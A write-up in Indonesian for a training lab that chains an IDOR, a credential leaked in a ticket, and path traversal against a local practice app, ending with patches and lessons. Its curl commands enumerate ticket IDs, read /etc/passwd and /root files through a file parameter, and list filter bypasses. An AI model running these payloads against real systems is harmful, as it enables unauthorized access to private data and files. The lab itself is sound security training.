# Writeup — Lab 03: IDOR → Credential Leak → Path Traversal

**Tingkat:** Sedang · **Target:** `http://127.0.0.1:8003` · **Modul:** Web Exploitation (Sesi 8 & 10)

Lab ini **rantai tiga tahap**. Tiap tahap memberi kunci untuk tahap berikutnya.
Kalau satu tahap dilewat, flag root tidak akan didapat.

---

## Tahap 0 — Login & orientasi

```bash
curl -c cj.txt -X POST -d "username=guest&password=guest2026" http://127.0.0.1:8003/login
```

Cookie sesi berisi payload base64:

```json
{"user_id": 3}
```

Artinya kita Alex Kim, Employee ID 3, role Intern. Dashboard hanya menampilkan
tiket 2 dan 3 — yang `owner_id`-nya 3.

Petunjuk pertama: `/api/` menyebut ada endpoint `/api/ticket/<id>`.

---

## Tahap 1 — IDOR (flag user)

Endpoint **tidak memeriksa kepemilikan**. Ganti angka ID:

```bash
curl -b cj.txt http://127.0.0.1:8003/api/ticket/1
```

```json
{"id": 1, "owner_id": 1, "subject": "Confidential: Annual Security Audit",
 "description": "Annual security audit findings - CONFIDENTIAL.\n\nFLAG: FLAG{idor_breaks_access_control_e8ef8880}"}
```

**FLAG USER:** `FLAG{idor_breaks_access_control_e8ef8880}`

Tiket 1 milik Sarah Chen (IT Director). Kita tidak seharusnya bisa membacanya.

Sisir semua ID:

```bash
for i in $(seq 0 10); do echo "--- $i ---"; curl -s -b cj.txt http://127.0.0.1:8003/api/ticket/$i; done
```

---

## Tahap 2 — Kredensial admin bocor di tiket

Hasil penyisiran:

```bash
curl -b cj.txt http://127.0.0.1:8003/api/ticket/8
```

```
Temporary admin password has been reset per policy.
New credentials: admin / Cl3arD3sk_Adm1n_2026.
Also: the nightly backup job is failing to read /root/flag-root.txt
(permission denied).
```

Tiga informasi sekaligus:

1. **Kredensial admin** → eskalasi hak akses
2. **Lokasi flag root** → `/root/flag-root.txt`
3. **Fitur yang dipakai admin** → "log viewer", mengarah ke `/admin/logs`

---

## Tahap 3 — Login admin

```bash
curl -c ca.txt -X POST -d "username=admin&password=Cl3arD3sk_Adm1n_2026" http://127.0.0.1:8003/login
curl -b ca.txt http://127.0.0.1:8003/admin/
```

```json
{"panel": "ClearDesk Admin", "user": "Sarah Chen",
 "tools": {"log_viewer": {"endpoint": "/admin/logs?file=<filename>",
                          "available_logs": ["access.log","app.log","error.log"]}}}
```

Parameter `file` langsung digabung ke path tanpa validasi. Uji traversal:

```bash
curl -b ca.txt --get --data-urlencode "file=../../../../../../etc/passwd" http://127.0.0.1:8003/admin/logs
```

→ isi `/etc/passwd` keluar. Traversal berhasil.

Ambil flag root:

```bash
curl -b ca.txt --get --data-urlencode "file=../../../../../../root/flag-root.txt" http://127.0.0.1:8003/admin/logs
```

**FLAG ROOT:** `FLAG{path_traversal_to_root_4574a709}`

> Catatan: jumlah `../` menyesuaikan kedalaman direktori kerja proses.
> Kalau 6 level tidak cukup, tambah. Kalau kebablasan sampai `/`, kurangi.

---

## Rantai kelemahan

| # | Kelemahan | Dampak |
| :---: | :--- | :--- |
| 1 | **IDOR** — `/api/ticket/<id>` tidak cek `owner_id` | Baca tiket siapa pun |
| 2 | **Secret di data bisnis** — password admin di deskripsi tiket | Eskalasi ke admin |
| 3 | **Path traversal** — `file=` tanpa sanitasi | Baca file apa pun |
| 4 | Proses berjalan sebagai root | Traversal sampai `/root/` berhasil |

**Yang penting dipahami peserta:** IDOR saja tidak cukup untuk root. Harus
dapat kredensial admin dulu dari tiket. Kalau tahap 2 gagal, tahap 3 tidak
bisa dicapai — dan sebaliknya.

---

## Perbaikan (versi patched)

[`../labs/03-idor-traversal/patched/app.py`](../labs/03-idor-traversal/patched/app.py)

| Tahap | Fix |
| :---: | :--- |
| 1 | `if t["owner_id"] != uid and role != "IT Director": return 403` — otorisasi di query, bukan di UI |
| 1b | `/api/users` hanya untuk admin |
| 2 | Kredensial **tidak** disimpan di tiket; reset lewat password vault |
| 3 | Whitelist `{"app.log","error.log","access.log"}` + `os.path.basename()` + cek prefix path |
| 4 | Jalankan app sebagai user non-privileged, `chmod 600` file flag |

Uji versi patched:

```bash
# IDOR diblok
curl -b cj_patched.txt -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8013/api/ticket/1    # 403
# milik sendiri tetap boleh
curl -b cj_patched.txt -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8013/api/ticket/3    # 200
# traversal diblok, log normal tetap jalan
curl -b ca_patched.txt --get --data-urlencode "file=../../etc/passwd" http://127.0.0.1:8013/admin/logs  # 400
curl -b ca_patched.txt --get --data-urlencode "file=app.log" http://127.0.0.1:8013/admin/logs          # 200
```

---

## Pelajaran untuk lomba

1. **Otorisasi harus di setiap endpoint**, bukan hanya disembunyikan di UI.
   Menyembunyikan tombol ≠ menutup akses.
2. **Jangan simpan kredensial di data bisnis.** Tiket, komentar, catatan — semua
   bisa bocor lewat IDOR.
3. **Enumerasi itu murah.** `seq 0 10` cukup untuk menemukan tiket bocor.
4. **Path traversal butuh whitelist, bukan blocklist.** Memfilter `../` mudah
   dilewati (`....//`, encoding URL, `..%2f`). Whitelist nama file tidak bisa dilewati.
5. **Privilege proses menentukan dampak.** App sebagai root = traversal sampai `/root/`.
